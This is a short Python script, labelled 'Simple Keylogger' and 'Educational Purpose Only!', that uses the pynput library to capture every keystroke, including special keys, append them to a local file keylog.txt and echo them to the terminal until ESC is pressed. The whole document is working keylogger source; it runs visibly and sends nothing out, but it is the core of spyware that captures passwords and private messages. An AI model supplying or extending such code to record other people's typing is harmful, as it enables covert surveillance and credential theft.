from pynput import keyboard
import datetime
import os

# Log file
log_file = "keylog.txt"

def on_press(key):
    try:
        # Normal keys
        char = key.char

        if char is None:
            return

    except AttributeError:
        # Special keys
        if key == keyboard.Key.space:
            char = " "
        elif key == keyboard.Key.enter:
            char = "\n"
        elif key == keyboard.Key.backspace:
            char = "[BACKSPACE]"
        elif key == keyboard.Key.tab:
            char = "[TAB]"
        else:
            char = f"[{key}]"

    # Save to file
    with open(log_file, "a", encoding="utf-8") as f:
        f.write(char)

    # Show in terminal
    print(f"Key pressed: {char}")

def on_release(key):
    # Stop on ESC
    if key == keyboard.Key.esc:
        print("\n Keylogger stopped!")
        return False

def main():
    print("=" * 40)
    print("   Simple Keylogger")
    print("=" * 40)
    print(" Educational Purpose Only!")
    print(" Keys saving to: keylog.txt")
    print(" Press ESC to stop\n")

    # Start logging
    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    ) as listener:
        listener.join()

    print(f"\n Log saved to: {log_file}")

if __name__ == "__main__":
    main()